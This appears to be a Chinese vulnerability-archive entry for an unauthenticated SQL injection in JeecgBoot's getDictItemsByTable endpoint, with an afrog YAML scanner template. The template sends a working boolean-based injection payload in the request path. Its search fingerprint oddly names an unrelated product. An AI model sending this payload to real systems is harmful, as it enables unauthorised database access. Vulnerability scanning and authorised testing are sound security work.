---
title: 'jeecg-boot-getdictitemsbytable-sqli: jeecg-boot getDictItemsByTable接口存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: jeecg
product: jeecg boot getdictitemsbytable sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeecg-boot-getdictitemsbytable-sqli.yaml
biupoc_url: https://poc.biu.life/ti/3nd7peJWglBtmrT_yfgctgL9o2XlbGY_JWAxxbhHP3twOIgekFg6B5Qa__gXw0RE-XbJNkq9mZRByCCFyS_YPUYmkPrvzvPT2PbaXs3pDolvA3B-EnSAM1-GERwe7Vs9F9l4l9urbGHE9Iw
references:
- https://github.com/jisi-001/CVE-2024-48307POC
- https://www.ddpoc.com/DVB-2024-8254.html
- https://developer.aliyun.com/article/1505047
- https://cn-sec.com/archives/4338696.html
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://github.com/emadshanab/goby-POC3/blob/master/jeecg-boot/jeecgboot_getDictItemsByTable_sql.py
- https://buaq.net/go-208054.html
- https://cn-sec.com/archives/2371057.html
---

# jeecg-boot-getdictitemsbytable-sqli: jeecg-boot getDictItemsByTable接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3nd7peJWglBtmrT_yfgctgL9o2XlbGY_JWAxxbhHP3twOIgekFg6B5Qa__gXw0RE-XbJNkq9mZRByCCFyS_YPUYmkPrvzvPT2PbaXs3pDolvA3B-EnSAM1-GERwe7Vs9F9l4l9urbGHE9Iw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jeecg boot getdictitemsbytable sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

在 JeecgBoot v3.7.1 中，getDictItemsByTable组件存在 SQL 注入漏洞。攻击者可以利用该漏洞在无需权限的情况下查询数据库，导致数据库信息泄露fofa: app="孚盟软件-孚盟云"

## PoC

```yaml
id: jeecg-boot-getdictitemsbytable-sqli

info:
  name: jeecg-boot getDictItemsByTable接口存在SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    在 JeecgBoot v3.7.1 中，getDictItemsByTable组件存在 SQL 注入漏洞。攻击者可以利用该漏洞在无需权限的情况下查询数据库，导致数据库信息泄露
    fofa: app="孚盟软件-孚盟云"
  reference:
    - https://mp.weixin.qq.com/s/sb2Vr3_nn9BkYjP9rbBHrQ
  tags: jeecg-boot,sqli
  created: 2025/08/22

rules:
  r0:
    request:
      method: GET
      path: /api/sys/ng-alain/getDictItemsByTable/' from sys_user/(SELECT CONCAT(CONCAT('qzkqq',(CASE WHEN (8960=8960) THEN '1' ELSE '0' END)),'qbvkq')), '/x.js
    expression: response.status == 200 && response.body.bcontains(b'qzkqq1qbvkq')

expression: r0()
```

独立文件：[`pocs/2025/2025_jeecg-boot-getdictitemsbytable-sqli-jeecg-boot-getdictitemsbytable接口存在sql注入漏洞.yaml`](../../pocs/2025/2025_jeecg-boot-getdictitemsbytable-sqli-jeecg-boot-getdictitemsbytable接口存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeecg-boot-getdictitemsbytable-sqli.yaml
- https://github.com/jisi-001/CVE-2024-48307POC
- https://www.ddpoc.com/DVB-2024-8254.html
- https://developer.aliyun.com/article/1505047
- https://cn-sec.com/archives/4338696.html
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://github.com/emadshanab/goby-POC3/blob/master/jeecg-boot/jeecgboot_getDictItemsByTable_sql.py
- https://buaq.net/go-208054.html
- https://cn-sec.com/archives/2371057.html
